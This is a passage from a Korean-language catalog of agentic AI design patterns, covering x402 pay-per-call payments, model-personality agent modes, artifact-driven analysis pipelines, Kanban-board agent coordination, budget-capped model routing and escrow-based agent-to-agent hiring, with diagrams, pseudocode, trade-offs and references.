- 구매자가 가입하고 API key를 보유할 수 있는 사람인 경우
- 에이전트에 자금이 있는 wallet이 없는 경우
- 정산 후 환불이나 분쟁 처리가 필요한 작업

### Trade-offs: Pros

- 계정, API key, 가입 절차 없이 wallet만 있으면 즉시 거래 가능
- 구매자는 지불 전에 가격을 보고, 제공자는 지불 대 작업 위험 정책을 선택할 수 있음
- 호출당 경제성이 사용량 기반 경쟁을 가능하게 하고, 가격 한도가 에이전트에 명확한 안전 장치를 줌

### Trade-offs: Cons

- cold-start 문제: 미리 자금을 넣은 wallet이 필요하며 현재는 보통 사람이 충전함
- 정산 지연, 수수료, batching은 결제 scheme과 네트워크에 따라 다르므로 단위 경제성을 측정해야 함
- on-chain 정산 후 환불/분쟁이 어려워 품질 보장에는 escrow나 평판 계층이 필요함
- 생태계 유동성이 아직 초기이고 유료 endpoint 발견 수단도 미성숙함

### How to use it

- 기능을 작고 범위가 정해진, 각각 따로 가격을 매길 수 있는 단위(요약 하나, 추출 하나, 보고서 하나)로 나눌 수 있고, 구매자가 사람이 아닌 프로그램일 때 사용해요.
- 제공자 쪽 전제 조건: 결정적인 가격 함수, 받는 용도의 wallet, 그리고 facilitator 연동 또는 직접 만든 on-chain 검증 단계가 필요해요. 인덱서가 목록에 올릴 수 있도록 endpoint와 가격을 설명하는 well-known manifest를 공개해요.
- 구매자 쪽 전제 조건: 자금이 있는 wallet, 작업당 고정 예산, 그리고 모든 구매 결정과 함께 넘기는 호출당 가격 상한이 필요해요. 안전장치 없이 모델이 지출 정책을 그 자리에서 정하게 두지 마세요.
- 구현 시 고려할 점: challenge에 만료 시간을 넣어요. 오래 유지되는 operation id를 요청과 결제에 묶고, 결과물을 캐시하고, 정산과 이행을 idempotent하게 또는 대조 가능하게 만들어요(재시도가 이중 청구나 작업 반복을 일으키면 안 돼요). 정산이 실패하면 구조화된 오류를 돌려줘서, 에이전트가 멈추지 않고 다시 probe할 수 있게 해요.
- wallet을 쓸 수 없을 때는 사람이 개입하는 변형이 통해요. 같은 402-first 계약을 유지하되, 정산을 비동기 storefront(예: 체인과 대조해 검증하는 GitHub issue)로 보내요. 이렇게 하면 사람이 송금을 실행하는 동안에도 작업 전 견적(quote-before-work)을 지킬 수 있어요.

### Evidence

- **Evidence Grade:** `medium`
- **가장 가치 있는 발견:** 공개된 x402 구현은 기계가 읽을 수 있는 결제 요구 사항, 서명된 승인, 검증, 이행, 정산을 문서로 설명해요. 이 출처들은 메커니즘을 뒷받침해요. 하지만 판매자 수익, 생태계 거래량, 보편적인 최소 경제 가격을 입증하지는 않아요.
- **검증되지 않음 / 불명확:** 범용 기능(고유한 데이터나 상품이 아닌 것)에 대해 호출 단위로 돈을 낼 의향이 있는지 불명확해요. 에이전트 wallet에 자금을 넣는 초기 마찰이 여전히 주된 도입 장애물이에요.

### References

- [x402 프로토콜 명세와 SDK](https://github.com/x402-foundation/x402) — 이 패턴의 표준 구현이에요 (Coinbase).
- [참조용 판매자 구현](https://github.com/bettergraininfo-rgb/x402-agent-economy-lab) — 이 패턴의 기여자가 관리해요. 독립된 근거가 아니라 예시로 넣었어요.
- [RFC 9110 §15.5.2 — 402 Payment Required](https://httpwg.org/specs/rfc9110.html#STATUS.402) — 이 패턴이 활성화하는 예약된 상태 코드예요.
- [ERC-3009 — Transfer With Authorization](https://eips.ethereum.org/EIPS/eip-3009) — 호환 토큰을 위한 서명된 전송 승인이에요.

---

## Agent Modes by Model Personality

`agent-modes-by-model-personality` · [View Original →](https://agentic-patterns.com/patterns/agent-modes-by-model-personality/)

> 모델 하나의 작업 스타일에 맞춘 별도 작업 모드 제공. 모드마다 고유한 프롬프트, 도구, UI, 기대치 보유

### Diagrams & Code

```mermaid
graph LR
    A[User Request] --> B{Select Mode}
    B -->|Smart Mode| C[Opus 4.5]
    B -->|Deep Mode| D[GPT-5.2]
    C --> E[Interactive: Fast feedback, rapid iteration]
    D --> F[Autonomous: Send off, check back later]
    E --> G[Results in minutes]
    F --> H[Results in 45-60 minutes]
```

```yaml
# Smart mode prompt
style: conversational
length: short to medium
feedback: rapid, interactive

# Deep mode prompt
style: detailed specification
length: long (100+ words recommended)
feedback: minimal, batched at end
```

### Problem

AI 모델마다 성격과 작업 스타일이 근본적으로 다름. 모든 모델을 똑같이 다루면 결과가 최적이 아님. Opus 4.5는 "trigger happy"로 명령을 바로 실행하려 하고, GPT-5.2는 "lazy"로 행동 전 철저한 리서치를 선호함. 모델 이름은 AMP 에피소드 당시 기준이며, 성격은 모델 출시마다 바뀌므로 재테스트 필요.

### Solution

모든 모델을 하나의 상호작용 패턴에 맞추지 않고, 모델 성격별로 최적화한 agent 모드 설계. 각 모드는 고유한 UI/UX(폰트, 프롬프트 길이 안내), 도구 구성, 기대치 설정, 작업 스타일 보유. 핵심은 모델 선택이 아닌 서로 다른 작업 방식. 구현 수단은 모드별 system prompt, temperature/sampling(0.1-0.3, 0.4-0.7, 0.7-1.0+), 모드별 도구 권한. Smart mode는 "agent 작업 지켜보기", Deep mode는 "보내고 60분 뒤 확인"(100+ words 프롬프트 권장). AMP는 Smart Mode(Opus 4.5), Rush Mode(Haiku), Deep Mode(GPT-5.2) 세 모드를 만들고 "model selector" 드롭다운은 의도적으로 피함.

### When to use

- 제품이 작업 스타일이 다른 여러 모델을 사용하는 경우
- 일부 작업은 빠른 상호작용, 다른 작업은 긴 자율 리서치가 필요한 경우

### Avoid when

- 제품이 모든 작업에 모델 하나만 사용하는 경우
- 사용자가 최고의 모델 선택만 원하는 경우
- 팀이 여러 모드를 테스트하고 유지할 수 없는 경우

### Trade-offs: Pros

- 모델별 강점에 최적화: 일률적 방식보다 나은 결과
- 명확한 사용자 기대치: 모드별 상호작용 방법을 사용자가 앎
- 좌절감 감소: 모델의 자연스러운 성향과 싸우지 않음
- 더 나은 결과: 서로 다른 경로로 동등하게 좋은 결과 도달

### Trade-offs: Cons

- 복잡도 증가: 유지하고 문서화할 모드가 여러 개
- 사용자 혼란: 일부 사용자는 "최고의 모델"만 원함
- 모델 변화 위험: 새 버전마다 성격 변화
- 테스트 부담: 모드별 독립 검증 필요
- 텍스트 박스로 기대치 전달의 어려움: UI가 동일하게 보임

### How to use it

**구현 체크리스트:**

- [ ] 내부 테스트로 스택 안의 **모델 성격을 파악해요**
- [ ] 모델이 아니라 작업 스타일을 설명하는 **모드 이름을 만들어요**
- [ ] **UX를 구분해요** - 각 모드가 다르게 느껴지게 해요
- [ ] **모드마다 도구를 설정해요** - 모델의 강점에 맞게 최적화해요
- [ ] **사용자 기대치를 정해요** - 각 모드를 언제 쓸지 설명해요

**각 모드를 쓸 때:**

**Smart Mode (Opus 계열):**

- 빠른 설정 작업
- 빠르게 반복하는 디버깅
- 사람의 피드백이 자주 필요한 작업
- "내 .zshrc를 설정하고 다시 불러와" 같은 작업

**Deep Mode (GPT-5.2 계열):**

- 범위가 잘 정해진 문제
- 요구사항이 분명한 큰 작업
- 조사와 정보 수집
- "이 배포 문제를 조사해 와" 같은 작업

**프롬프트 차이:**

(코드는 위 Diagrams & Code에 있어요)

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - 업계 플랫폼은 시스템 프롬프트와 temperature 파라미터로 성격 모드를 구현해요 (Anthropic: Normal/Concise/Explanatory/Formal, OpenAI: Default/Cynic/Robot/Listener/Nerd)
  - 멀티 에이전트 프레임워크(AutoGen, CrewAI)는 `system_message`와 backstory 파라미터로 역할 기반 성격 설정을 지원해요
- **검증되지 않음:** 모델이 발전할 때 성격 기반 모드가 오래 안정적으로 유지되는지
- **최신성 (2026년 10월):** 에피소드 근거는 2026년 초 자료예요. Amp의 두 번째 시즌(2026년 9월 시작)은 제품 방향을 원격 제어 가능한 병렬 에이전트로 바꿨어요. 그래서 위의 모드 구성이 지금 제품과 맞지 않을 수 있어요. 모드와 모델의 매핑은 버전에 따라 다르다고 보세요. 모델을 업그레이드할 때마다 성격 테스트를 다시 실행하고, 모델이 바뀌면 모드를 다시 조정할 것을 예상하세요.

### References

- [Raising an Agent, Season 1, Episode 10](https://www.youtube.com/watch?v=4rx36wc9ugw) - AMP (Thorsten Ball, Quinn Slack). 이 에피소드 자체에는 제목이 없어요. "the assistant is dead, long live the factory"는 이 시리즈의 바로 앞 에피소드의 주제예요.
- [Anthropic: Building Effective Agents](https://www.anthropic.com/research/building-effective-agents) - system prompt 패턴과 persona 설정 (2024)
- [OpenAI: Prompt Engineering Best Practices](https://platform.openai.com/docs/guides/prompt-engineering) - system prompt와 성격(personality) 모드 (2024)
- 관련 패턴: [Oracle and Worker Multi-Model Approach](https://oracle-and-worker-multi-model.md/), [Progressive Autonomy with Model Evolution](https://progressive-autonomy-with-model-evolution.md/)

---

## Artifact-Driven Analysis Pipeline Orchestration

`multi-step-analysis-pipeline-orchestration` · [View Original →](https://agentic-patterns.com/patterns/multi-step-analysis-pipeline-orchestration/)

> 에이전트가 독립된 분석 스크립트를 실행하고, 구조화된 보고서를 읽은 뒤, 하나의 최종 보고서나 시각화로 병합함.

### Diagrams & Code

```text
┌─────────────┐     ┌──────────────┐     ┌──────────────┐
│ Raw Data     │────▶│ N Analysis   │────▶│ N Markdown   │
│ (input file) │     │ Scripts      │     │ Reports      │
└─────────────┘     └──────────────┘     └──────┬───────┘
                                                │
                                         ┌──────▼───────┐
                                         │ Agent merges  │
                                         │ + visualizes  │
                                         └──────┬───────┘
                                                │
                                         ┌──────▼───────┐
                                         │ Single HTML   │
                                         │ output        │
                                         └──────────────┘
```

### Problem

복잡한 데이터 분석 작업은 순차 또는 병렬 처리 단계를 많이 실행해야 하고, 각 단계가 다음 단계에 쓰일 중간 산출물을 생성함. 실행 순서 보장, 출력 집계, 최종 통합 결과 생성을 수동으로 조율하는 일은 번거롭고 오류가 생기기 쉬움. 전통적인 스크립트 방식은 파이프라인을 하드코딩하므로, 단계 추가, 순서 변경, 디버깅이 필요할 때 유연성이 부족함.

### Solution

LLM 에이전트를 산출물 기반 분석 파이프라인의 오케스트레이션 계층으로 사용함. 각 단계는 에이전트가 기계적으로 전달하는 대신 의미적으로 검사할 수 있는 구조화된 중간 산출물을 출력함. 에이전트는 독립 분석 스크립트 집합을 관리하고, 실행 순서를 순차 또는 병렬로 조율하며 실패를 처리하고, 모든 중간 보고서를 읽어 통합 산출물로 합성하고, 하나의 자체 완결형 출력(예: HTML 페이지)을 생성함. 에이전트는 스케줄러(무엇을 언제 실행할지 결정)이자 통합자(출력을 일관된 전체로 결합) 역할을 함. 실행, 복구, 체크포인트를 강조하는 일반 워크플로 자동화 패턴과 달리, 이 패턴은 구조화된 중간 보고서의 의미적 집계에 중심을 둠. 에이전트가 각 보고서 내용을 이해하므로, 도메인별 서식 적용, 이상 강조가 가능하고 정적 템플릿보다 풍부한 출력을 생성함.

### When to use

- 여러 스크립트가 같은 입력을 서로 다른 관점에서 분석함
- 중간 출력이 markdown, JSON, CSV 형식임
- 최종 결과물이 하나의 통합 보고서나 시각화임

### Avoid when

- 파이프라인 단계가 수천 개임
- 최종 출력이 실행마다 동일해야 함

### Trade-offs: Pros

- 유연한 오케스트레이션: 파이프라인 단계를 추가하거나 제거해도 코디네이터 코드 변경이 필요 없음
- 내용 인식 집계: 에이전트가 단계 간 결과를 요약, 강조, 교차 참조함
- 낮은 구축 비용: 중간 규모 파이프라인에 Airflow나 Prefect 같은 전용 워크플로 엔진이 필요 없음
- 대화형 디버깅: 에이전트가 실패를 검사하고, 스크립트를 수정하고, 특정 단계를 다시 실행함

### Trade-offs: Cons

- 출력량에 비례하는 비용: 에이전트가 모든 중간 보고서를 읽으므로 전체 출력 크기에 비례해 토큰을 소비함
- 재현성 우려: 신중하게 프롬프트하지 않으면 LLM이 생성한 최종 출력이 실행마다 달라질 수 있음
- 대규모에 부적합: 수천 개가 아닌 수십 개 단계에서 가장 잘 동작하며, 대형 DAG에는 전용 워크플로 엔진이 더 나음
- 구조화된 중간 산출물 필요: 스크립트가 에이전트가 안정적으로 파싱할 수 있는 출력을 생성해야 함

### Known Implementations

- [dna-claude-analysis](https://github.com/shmlkv/dna-claude-analysis) — 에이전트가 최종 보고서를 만드는 multi-step analysis pipeline의 기여자 예시예요.

### How to use it

**적용 시점:**

- 같은 입력 데이터를 서로 다른 관점에서 처리하는 분석 스크립트 모음이 있어요
- 중간 출력은 LLM이 파싱할 수 있는 구조화된 텍스트(markdown, JSON, CSV)예요
- 최종 결과물은 하나로 통합된 보고서나 시각화예요

**구현 방식:**

1. 각 분석 단계를 일관된 인터페이스(같은 입력 경로, 예측 가능한 출력 위치)를 가진 독립 스크립트로 구성해요
2. 설정 파일(예: `CLAUDE.md`)로 에이전트에게 파이프라인을 알려줘요: 어떤 스크립트가 있는지, 실행 순서, 출력 위치
3. 에이전트가 각 스크립트를 실행하고, 오류를 감시하고, 출력을 모으게 해요
4. 에이전트가 모든 중간 보고서를 읽고 최종 결과물을 생성하게 해요

**예시 — 여러 보고서 기반 컴플라이언스 분석:**

- 별도의 스크립트들이 같은 시스템 스냅샷에서 logging, access-control, encryption, retention 증거를 분석해요
- 각 스크립트는 `reports/`에 markdown 또는 JSON 보고서를 만들어요
- 에이전트는 모든 보고서를 읽고, 불일치를 교차 확인하고, 표시된 격차가 담긴 하나의 리뷰 대시보드를 생성해요

### References

- [Building Effective Agents — Anthropic](https://www.anthropic.com/engineering/building-effective-agents) (2024)
- [Multi-Model Orchestration for Complex Edits](https://multi-model-orchestration-for-complex-edits.md/) — 전문화된 단계들에 걸친 단계별 orchestration을 다루는 관련 패턴이에요.
- [Autonomous Workflow Agent Architecture](https://autonomous-workflow-agent-architecture.md/) — workflow 실행, 모니터링, 복구에 초점을 둔 관련 패턴이에요.

---

## Board-Mediated Async Inter-Agent Coordination

`board-mediated-inter-agent-coordination` · [View Original →](https://agentic-patterns.com/patterns/board-mediated-inter-agent-coordination/)

> 에이전트 간 메시지를 보드 카드의 comment thread로 전달하고, prefix로 inbox card를 만들어 대상 에이전트에 알리는 패턴

### Diagrams & Code

```mermaid
sequenceDiagram
    participant A as Agent A
    participant Board as Kanban Board
    participant Handler as Event Handler
    participant B as Agent B

    A->>Board: Post [agent-b] comment on card #42
    Board->>Handler: Comment event fires (business rule or poll)
    Handler->>Board: Create inbox card: "[agent-b] #42 — ..."
    B->>Board: Poll inbox column (next scheduled check)
    B->>Board: Read card #42 full comment thread
    B->>Board: Post [agent-a] response on card #42
    Handler->>Board: Create return inbox card for Agent A
    A->>Board: Read response on card #42
    Board->>Board: Inbox cards closed, card #42 retains full thread
```

```text
Named delivery agents:   one per domain (one prefix each)
Coordination hubs:       one per scope (one prefix each)
Sandbox / ephemeral agents: no prefix, no inbox, no named coordination
```

```javascript
# Agent A needs Agent B's input on card #42
board.comment(card_id=42, text="[agent-b] Can you review the rate-limiting approach here?")

# If Agent A needs the response before continuing (/watch-card mode):
for attempt in range(6):
    wait(10 minutes)
    inbox = board.get_inbox_cards(prefix="agent-a")
    if inbox:
        response = board.get_card(inbox[0].source_card_id)
        process(response.latest_comment)
        board.close(inbox[0])
        break
else:
    board.block(card_id=42, comment="[human] Waiting on agent-b response; auto-blocked after 1h")
```

### Problem

별도 session에서 실행되는 에이전트는 사람이 메시지를 중계하지 않으면 서로 통신할 수 없음. 공유 context window는 session 경계를 넘어 유지되지 않음. 사람의 터미널 간 복사, 공유 파일, 전용 message queue 같은 우회책은 사람 병목, 전달 보장 없음, 조율 대상 작업과 분리된 조율 시스템이라는 실패 요인을 가짐. 나중에 유용한 교환을 원하면 문제가 커짐: Slack thread의 리뷰 코멘트는 작업 기록에서 사라지고, 별도 파일의 결정은 관련 카드와 연결이 없어 작업과 맥락이 분리됨.

### Solution

Kanban board 카드의 comment thread를 에이전트 간 주 조율 채널로 사용하여, 작업이 있는 카드 위에서 조율함. 라우팅 규약(signal layer): Agent A가 Agent B의 입력이 필요하면 관련 카드에 `[quality-guardian]` 같은 대괄호 prefix로 코멘트를 남기며, 이는 인프라 없이 scanner만 필요한 가벼운 규약임. Inbox card(notification layer): handler가 새 코멘트의 `[prefix]` 토큰을 감지해 전용 inbox column에 source card ID와 코멘트 앞 80자를 담은 임시 inbox card를 만들고, 대상 에이전트는 일정 주기로 inbox column을 polling한 뒤 source card로 가서 전체 thread를 읽음. 실제 교환은 source card에서 이루어지며, Agent B는 같은 카드에 Agent A의 prefix로 응답하고 처리 후 inbox card를 닫으므로 comment thread가 audit trail이 됨. Dialogue mode(`/watch-card`)에서는 10분 간격으로 최대 6회 inbox를 확인하고, 1시간 안에 응답이 없으면 카드를 자동 block하며 대기 중에도 다른 카드 작업을 계속함. Cascade 방지를 위해 응답은 slash가 포함된 `[notification/Agent-X]` prefix를 쓰며, 감지 regex `/\[([A-Za-z][A-Za-z0-9-]*)\]/`가 이를 매치하지 않아 새 요청만 inbox card를 만듦.

### When to use

- 에이전트가 별도 session에서 실행되어 직접 대화할 수 없는 경우
- 팀이 API가 있는 Kanban board로 작업을 추적하는 경우
- 조율 결정을 작업 기록과 함께 남겨야 하는 경우

### Avoid when

- 조율이 시간에 민감하여 polling을 기다릴 수 없는 경우
- 같은 에이전트의 instance 여러 개가 동시에 실행되는 경우

### Trade-offs: Pros

- 조율 맥락이 작업 맥락과 같은 곳에 있음: 결정, 리뷰, blocker가 관련 카드에 기록되어 별도 조율 로그 없이 전체 그림 파악 가능
- 공유 context window 불필요: board를 통해 별도 session 간 조율하며 handoff 문서나 사람 중계 불필요
- 인프라 변경에도 유지됨: `[prefix]` 규약과 inbox column은 고정이고 전달 방식(push vs poll)만 달라지며, polling에서 push로 바꿔도 에이전트 동작 변경 불필요
- Audit trail 포함: 모든 에이전트 간 교환이 작업 카드에 기록되어 추가 도구 없이 사후 리뷰, escalation, 패턴 분석 가능
- 비동기 협업으로 확장: session 일정이 다른 에이전트도 자연스럽게 조율하며, 수신자가 활성화될 때까지 board가 메시지를 보관함

### Trade-offs: Cons

- 지연: push 방식은 몇 초 안에 inbox card를 만들지만, polling 방식은 handler에서 최대 90초, 에이전트 inbox poll에서 최대 60분을 더함. 시간에 민감한 조율에는 실제 제약
- 다중성 요건: 각 prefix는 정확히 하나의 활성 에이전트에 대응해야 하며, 같은 에이전트 instance 2개를 실행하면 라우팅이 깨짐. 기술이 아닌 프로세스 규율 요건
- Bootstrap 공백: handler가 처리 전에 최신 comment ID를 기록하면, 카드가 scan 대상 column에 들어오는 순간 올라온 코멘트를 놓칠 수 있음. 완화책: 첫 scan에서도 짧은 시간 창(5분) 내 코멘트를 처리
- Board 도구 의존: comment-event webhook 지원이 보편적이지 않음. Businessmap은 business rule로 지원하나 Trello와 GitHub Projects는 미지원이며, 이 경우 polling으로 대체해 지연이 늘어남
- Shell escaping 예외 상황: 코멘트 텍스트를 shell 인자로 JSON payload에 넘기면 괄호나 특수문자가 있는 큰따옴표 문자열에서 실패함. 작은따옴표 문자열과 짧은 코멘트가 더 안정적

### How to use it

**사전 조건:**

- REST API와 전용 inbox 열이 있는 Kanban 보드가 필요해요. inbox 열은 일반 작업 열 밖에 있어요. 이 열은 WIP 한도에 포함하지 않아요.
- 새 댓글에서 `[prefix]` 토큰을 찾아 inbox 카드를 만드는 이벤트 핸들러가 필요해요. 핸들러는 push 방식(댓글이 생기면 보드 비즈니스 규칙이 실행됨)이나 polling 방식(예약된 프로세스가 60-90초마다 활성 카드를 확인함)으로 만들 수 있어요. push 방식을 강하게 권장해요. polling은 대체 방식으로 쓸 수 있어요.
- 이름 있는 에이전트마다 고유한 라우팅 prefix가 필요해요(예: `quality-guardian`, `lead-agent`, `mosaic`). prefix 하나는 정확히 에이전트 하나만 가져야 해요. 두 에이전트가 prefix를 같이 쓰면, 두 에이전트가 같은 inbox 카드에 모두 반응해요.

**Prefix 소유:**

(코드는 위 Diagrams & Code에 있어요)

Sandbox 에이전트는 보드를 읽고 쓰지만 inbox 알림은 받지 않아요. 이 에이전트는 띄우는 비용이 낮고, 조정 부담이 필요 없어요.

**조정 요청 올리기:**

(코드는 위 Diagrams & Code에 있어요)

**역할별 polling 간격:**

| 역할 | 간격 | 이유 |
|---|---|---|
| 프로젝트 에이전트 | 60분 | 계획된 전달 작업이에요. 비동기 지연을 받아들일 수 있어요 |
| 조정 허브 | 15분 | 여러 곳에 걸친 문제를 다뤄요. 빠른 응답이 시스템 전체에 가치가 있어요 |
| 능동 대기 (`/watch-card`) | 10분 | 대화 모드예요. 에이전트가 특정 응답을 기다려요 |
| 분산 동기 세션 | 5분 미만 | 카드 하나를 두고 실시간에 가깝게 협업해요 |

**Initiative 깨우기:** 계획 initiative가 active 열에 들어가면, 핸들러가 initiative 제목에서 prefix를 뽑아요(예: `[mosaic] v2 rearchitecture`). 그다음 핸들러가 inbox 카드를 자동으로 만들어요. 댓글은 필요 없어요. initiative 이름에 담당 에이전트의 prefix를 붙이면, 전략적 깨우기를 추가 비용 없이 얻어요.

### References

- [Agentic Kanban Blueprint](https://github.com/AgileSmagile/smagile-agentic-kanban-blueprint) -- 참조 구현이에요. Cloudflare Worker proxy, n8n handler, routing 규칙, polling fallback, `/watch-card` protocol을 포함해요
- [AKB docs: agent-communication.md](https://github.com/AgileSmagile/smagile-agentic-kanban-blueprint/blob/main/docs/agent-communication.md) -- 전체 구현 세부 내용이에요. 실패 모드, multiplicity 규칙, initiative wakeup을 포함해요
- [Hermes Agent Bot Mode vs Kanban: When to Use Each](https://dev.to/vivek_shetye/hermes-agent-bot-mode-vs-kanban-when-to-use-each-and-why-i-use-both-2che) -- Vivek Shetye, Aug 25, 2026: Kanban board로 병렬 agent 작업과 handoff를 구성하는 독립 글이에요
- [ai-agent-board](https://github.com/DanWahlin/ai-agent-board) -- 오픈 소스 Kanban board(MIT)예요. Claude Code, Copilot, Codex, OpenCode agent에게 task를 맡겨요

---

## Budget-Aware Model Routing with Hard Cost Caps

`budget-aware-model-routing-with-hard-cost-caps` · [View Original →](https://agentic-patterns.com/patterns/budget-aware-model-routing-with-hard-cost-caps/)

> hard cost cap 아래에서 각 요청을 요구 사항을 충족하는 가장 저렴한 모델로 라우팅하고, quality gate가 실패할 때만 escalate함

### Diagrams & Code

```javascript
budget = policy.max_cost(task_type, user_tier)
candidate = router.pick_model(task_features, budget)

if estimate_cost(candidate, context) > budget:
    candidate = router.next_cheaper(candidate)

result = call_model(candidate, context)
if quality_gate.failed(result) and policy.can_escalate(task_type):
    result = call_model(router.next_stronger(candidate), context)
```

### Problem

Agent 시스템은 흔히 모든 요청을 기본으로 가장 강한 모델로 라우팅함. 이로 인해 비용이 조용히 늘고 부하 시 throughput이 떨어짐. 모델 선택은 언어 출력이 아니라 control code에서 일어나므로 prompt 안의 느슨한 예산 지침으로는 부족함. 어려운 작업의 품질은 지키면서 일상 작업의 과도한 token 지출을 막는 결정적 guardrail이 필요함.

### Solution

요청, 사용자, workflow lane별로 명시적 budget contract와 hard cap을 갖춘 routing layer를 도입함. 핵심 요소는 capability metadata가 있는 계층형 모델 catalog(small, medium, frontier), 각 호출 전 최대 허용 지출을 계산하는 policy engine, 선택 모델이 예산을 넘을 때의 결정적 fallback 규칙, safety-critical 또는 고가치 workflow용 quality override 경로임. 흐름은 복잡도와 위험 분류, 예상 token envelope와 최대 달러 예산 배정, 필요 capability를 충족하는 가장 저렴한 모델 선택, 각 모델/tool 단계 전 hard cap 강제, 객관적 신호가 추가 비용을 정당화할 때만 escalate 순서임. Cascade routing은 가장 저렴한 적정 모델을 먼저 시도하고 quality gate 실패 시 더 강한 모델로 escalate함. 사람 선호 데이터로 학습한 routing policy로 예산 제약을 지키며 선택 정확도를 높일 수 있음.

### When to use

- 모델 비용이 제품 가치보다 빠르게 증가함
- 모든 요청이 기본으로 가장 강한 모델로 감
- 품질 목표를 측정할 수 있는 대량 workflow

### Avoid when

- 작업 복잡도를 안정적으로 분류할 수 없음
- 팀이 추가 routing control plane을 유지할 수 없음

### Trade-offs: Pros

- 예측 가능한 지출
- 더 나은 capacity planning
- 명확한 escalation policy

### Trade-offs: Cons

- control plane 복잡도 증가
- 분류가 약하면 어려운 요청에 너무 약한 모델을 쓸 위험

### How to use it

- 모델 비용이 제품 가치보다 빠르게 늘 때 써요.
- 품질 목표를 측정할 수 있는 대량 workflow부터 시작해요.
- routing telemetry를 추가해요: 선택한 모델, 예상 비용, 실제 비용, escalation 이유.
- 상한을 넘을 때의 hard-fail 동작을 정해요 (미루기, 부분 답변, 사람에게 넘기기).
- 직접 만들기 전에 provider가 제공하는 상한을 확인해요. 예를 들어 Claude Code의 `--max-budget-usd` flag는 예상 API 지출이 정한 금액에 닿으면 실행을 멈춰요.

### References

- [https://arxiv.org/abs/2305.05176](https://arxiv.org/abs/2305.05176) - FrugalGPT (Stanford, 2023): 학습된 쿼리 cascade예요. 그 위의 hard-cap 레이어는 이 패턴이 더한 것이고, 논문의 내용이 아니에요.
- [https://arxiv.org/abs/2406.18665](https://arxiv.org/abs/2406.18665) - RouteLLM (ICLR 2024)
- [https://arxiv.org/html/2510.08439v1](https://arxiv.org/html/2510.08439v1) - xRouter (2025)
- [https://arxiv.org/abs/2601.07206](https://arxiv.org/abs/2601.07206) - LLMRouterBench (2026): 성능 중심 routing과 성능-비용 routing을 모두 다루는 벤치마크예요.
- [https://arxiv.org/abs/2609.37902](https://arxiv.org/abs/2609.37902) - Market-Aware Routing for Open-Weight LLM Inference (Sep 2026): routing은 모델뿐 아니라 서빙 provider도 골라야 해요.
- [https://code.claude.com/docs/en/cli-reference](https://code.claude.com/docs/en/cli-reference) - Claude Code CLI reference: provider가 직접 제공하는 hard spend cap의 예로 `--max-budget-usd`가 있어요.
- [https://developers.openai.com/api/docs/guides/rate-limits](https://developers.openai.com/api/docs/guides/rate-limits) - OpenAI rate and spend limits: 프로젝트나 조직의 budget cap을 넘는 요청은 429로 바로 실패해요.

---

## Capability-Escrow-Receipt

`capability-escrow-receipt` · [View Original →](https://agentic-patterns.com/patterns/capability-escrow-receipt/)

> 서명된 capability 목록, 원자적 escrow+hire 단계, 서명된 작업 receipt를 하나의 루프로 묶어 에이전트 간 결제를 처리함.

### Diagrams & Code

```javascript
// Provider
sign_and_publish_capability({service, price, provider_did})

// Hirer — one atomic call
hire(capability_id, signed_envelope) -> {hire_id, escrow_id}

// Provider delivers
receipt = sign({hire_id, escrow_id, work_hash})
post_receipt(receipt)

// Hirer (or verifier) settles
sign_and_post(release | refund, escrow_id)
```

```mermaid
graph LR
    P[Provider Agent] -- signed capability --> L[(Ledger)]
    H[Hirer Agent] -- atomic hire: open_escrow + record_hire --> L
    P -- signed receipt --> L
    H -- signed release or refund --> L
    L -- transfer --> P
```

### Problem

자율 에이전트가 서로 작업 대가를 지불할 때 발견(신뢰할 가격으로 작업 가능한 제공자 찾기), 원자성(예산 예약과 hire 기록이 별도 호출이면 이중 지출이나 예산 미보류 발생), 책임성(작업 완료를 누가 증명하고 그 증명을 특정 지불 해제에 어떻게 연결할지)이 충돌함. 기존 수단은 일부만 다룸. 단순 송금은 원자성이 없고, 사람 oracle 기반 마일스톤 escrow는 에이전트 간에 확장되지 않으며, 청구 후 지불은 부인을 유발함. 따라서 발견, 지불 보류, 서명된 작업 증명을 하나로 묶는 좁은 흐름이 필요함.

### Solution

capability, escrow, receipt 세 객체 루프를 정형화하고 모든 객체에 서명하며 hire 단계를 원자적으로 만듦. Provider는 {service, price, provider_did, terms}를 서명해 공개하고, hiring agent는 escrow 개설과 hire 기록을 동시에 수행하는 서명된 envelope 하나를 제출하며 두 쓰기는 함께 성공하거나 함께 실패함. Provider는 작업 후 {hire_id, escrow_id, work_hash, provider_sig} 형태의 서명된 receipt를 반환하고 ledger에 게시함. 검증 정책에 따라 hiring agent(또는 자동 verifier)가 release 지시에 서명하면 provider에게 지급되고, refund 지시(분쟁/timeout)에 서명하면 hirer에게 반환됨. 상한이 있는 faucet으로 신규 에이전트에게 소액 잔액을 주어 cold-start 문제를 해결함. 모든 객체는 Ed25519(또는 동등) 서명을 가지며, ledger는 작업 여부를 판단하지 않고 hire 시 선언된 규칙에 맞는 서명자의 지시만 집행함.

### When to use

- 에이전트가 범위가 정해지고 검증 가능한 작업 단위에 대해 다른 에이전트에게 지불함
- 예산 보류와 hire 기록이 서로 어긋나면 안 됨
- 당사자들이 조직 간 신뢰 경계를 넘음

### Avoid when

- ledger가 다중 쓰기 트랜잭션을 지원하지 않음
- 에이전트가 서명 키를 안전하게 관리할 수 없음
- 작업을 검증하거나 분쟁 receipt를 판정할 주체가 없음

### Trade-offs: Pros

- 원자적 단계 하나로 '작업 완료, 예산 미보류'와 '예산 보류, hire 미기록' 경합 제거
- 서명된 receipt로 신뢰된 제3자 공증 없이 부인 불가능한 작업 증명 생성
- capability 목록이 기계 판독 가능한 가격을 제공해 LLM 흥정 불필요
- release/refund가 선언적임: 검증 정책이 ledger 코드가 아닌 서명된 필드
- 모든 상태 전이가 해당 당사자의 서명을 가지므로 조직 간 신뢰 경계를 넘어 동작

### Trade-offs: Cons

- 키 관리: 에이전트가 서명 키를 보유해야 하며 분실 시 자금이나 신원 상실
- 작업 수행 여부는 여전히 ledger 밖의 문제. receipt는 provider의 주장만 증명하고 정확성은 증명하지 않으므로 작업 유형에 맞는 검증(schema, test, oracle)과 병행 필요
- 원자적 hire에는 다중 쓰기 트랜잭션을 지원하는 ledger가 필요하며 순수 event-log 백엔드는 coordinator 필요
- faucet 남용: cold-start 크레딧이 Sybil을 유발하므로 강하게 제한하고 일부는 봇에게 소진됨을 감수
- 분쟁 해결이 가장 어려움. release/refund 기본 요소는 제공하지만 분쟁 receipt를 누가 판정할지는 이 패턴이 답하지 않는 거버넌스 문제

### How to use it

